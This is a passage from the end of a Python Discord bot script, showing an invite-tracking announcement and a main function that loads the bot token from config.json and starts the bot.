                await ch.send(embed=e_info("Invite", f"**{who}** → **{m}** +{r}"))
            except Exception:
                pass


def main():
    global _BOT
    bot = Wacker()
    _BOT = bot
    if not bot.cfg.token or bot.cfg.token == "PASTE_TOKEN":
        raise SystemExit("no token in config.json")
    try:
        bot.run(bot.cfg.token, log_handler=None)
    except discord.LoginFailure:
        raise SystemExit("invalid token")


if __name__ == "__main__":
    main()
